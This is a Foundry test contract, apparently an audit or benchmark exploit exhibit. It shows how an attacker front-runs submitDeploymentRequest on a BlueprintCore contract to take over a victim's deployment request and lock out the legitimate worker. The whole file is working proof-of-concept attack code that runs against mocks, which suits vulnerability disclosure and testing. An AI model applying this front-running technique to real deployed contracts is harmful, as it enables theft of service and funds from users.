// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_213_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant LEGIT_WORKER = address(0xC0FFEE);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 pidA = bytes32(uint256(1));
        bytes32 reqA = _createRequest(pidA);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legit claim failed before attack");

        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqB = _createRequest(pidB);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "operation still works");

        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status not pickup");
        assertEq(worker, ATTACKER, "attacker not worker");
        assertEq(blueprint.getDeploymentProof(reqB), "", "proof should be empty");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        mockToken.mint(VICTIM, 1000);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }
}
